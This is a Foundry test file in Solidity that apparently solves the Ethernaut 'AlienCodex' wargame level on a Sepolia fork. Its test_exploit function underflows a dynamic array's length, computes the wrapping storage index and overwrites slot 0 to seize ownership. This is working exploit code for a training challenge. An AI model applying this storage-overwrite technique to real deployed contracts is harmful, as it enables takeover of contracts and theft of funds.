//SPDX-License-Identifier: MIT
pragma solidity ^0.8.15;

import {Test, console} from "forge-std/Test.sol";

interface IAlienCodex {
    function owner() external view returns (address);
    function contact() external view returns (bool);
    function makeContact() external;
    function record(bytes32 _content) external;
    function retract() external;
    function revise(uint256 i, bytes32 _content) external;
}

contract TestAlienCodex is Test {
    IAlienCodex public codex;
    address spider = makeAddr("spider");

    address target = 0xbD4Ba3dd41ED2F121A58B717Ac2f17D4b34f9b82;

    function setUp() public {
        vm.createSelectFork(vm.envString("SEPOLIA_RPC_URL"));

        codex = IAlienCodex(address(target));
    }

    function test_owner() public {
        //Arrange //Act
        address owner = codex.owner();
        address _thisContract = address(this);
        console.log("Onwer of AlienCodex: ", owner);
        console.log("Address of Test contract: ", _thisContract);
    }

    function test_exploit() public {
        //Arrange
        bool contact_before = codex.contact();
        address codex_owner = codex.owner();
        //Act
        vm.startPrank(spider);
        codex.makeContact();
        bool contact_after = codex.contact();

        //Current length of Codex is 0 so, after calling retract(), 0 - 1 will cause an underflow
        // As 0.5.0 had no built in overflow checks, so the entire array length at slot 1 will wraps around 2^256 - 1, gives entire access to storage.
        codex.retract();

        uint256 index;
        uint256 h = uint256(keccak256(abi.encode(1)));
        unchecked {
            index = 0 - h;
        }
        bytes32 _content = bytes32(uint256(uint160(spider)));
        codex.revise(index, _content);

        address after_owner_codex = codex.owner();
        vm.stopPrank();
        //Assert

        assertEq(after_owner_codex, spider);
    }
}
